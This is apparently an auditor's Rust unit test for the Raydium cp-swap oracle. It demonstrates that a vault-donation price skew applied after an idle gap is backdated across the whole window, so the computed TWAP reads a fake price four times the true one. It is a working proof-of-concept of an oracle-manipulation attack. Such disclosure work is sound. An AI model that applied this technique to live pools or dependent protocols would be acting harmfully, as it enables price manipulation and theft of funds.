// Drop-in unit test for programs/cp-swap/src/states/oracle.rs (inside `pub mod observation_test`).
// Exercises the REAL, unmodified `ObservationState::update` of the deployed source (commit 3d69122).
//
// Run (from a clone of raydium-io/raydium-cp-swap @ 3d69122, after pasting this into the
// observation_test module in states/oracle.rs):
//     cargo test --lib audit_oracle_donation_is_backdated_over_idle_gap -- --nocapture
// Result: PASS. Proves a donation-skewed spot price fed to update() after a long idle gap is
// backdated across the ENTIRE gap, so a downstream TWAP sampled across the window reads the fake price.

const Q32: u128 = (u32::MAX as u128) + 1;
fn price0(r0: u128, r1: u128) -> u128 { r1 * Q32 / r0 }

#[test]
fn audit_oracle_donation_is_backdated_over_idle_gap() {
    let (r0, r1) = (1_000_000_000u128, 1_000_000_000u128);
    let p_true = price0(r0, r1);        // 1.0 in Q32.32
    let p_fake = price0(r0, r1 * 4);    // 4.0 after donating 3*r1 into the vault
    let t0 = 1_000_000u64;
    let gap = 3600u64;                  // attacker-chosen idle window (no swaps)
    let t_attack = t0 + gap;

    // honest path: price stays true across the window
    let mut honest = ObservationState::default();
    honest.update(t0, p_true, price0(r1, r0)).unwrap();      // init
    let b_cum = honest.observations[honest.observation_index as usize].cumulative_token_0_price_x32;
    honest.update(t_attack, p_true, price0(r1, r0)).unwrap();
    let a_cum_h = honest.observations[honest.observation_index as usize].cumulative_token_0_price_x32;

    // attack path: the swap reads the post-donation vault, so update() gets p_fake
    let mut att = ObservationState::default();
    att.update(t0, p_true, price0(r1, r0)).unwrap();          // identical history
    let b_cum_a = att.observations[att.observation_index as usize].cumulative_token_0_price_x32;
    att.update(t_attack, p_fake, price0(r1 * 4, r0)).unwrap();
    let a_cum_a = att.observations[att.observation_index as usize].cumulative_token_0_price_x32;

    let twap_honest = (a_cum_h - b_cum) / gap as u128;
    let twap_attack = (a_cum_a - b_cum_a) / gap as u128;

    assert_eq!(twap_honest, p_true);                      // honest TWAP == true price
    assert_eq!(twap_attack, p_fake);                      // attack TWAP == fake price over WHOLE window
    assert_eq!(a_cum_a - b_cum_a, p_fake * gap as u128);  // injected delta == p_fake*gap (fully backdated)
    assert_eq!(twap_attack / twap_honest, 4);
}
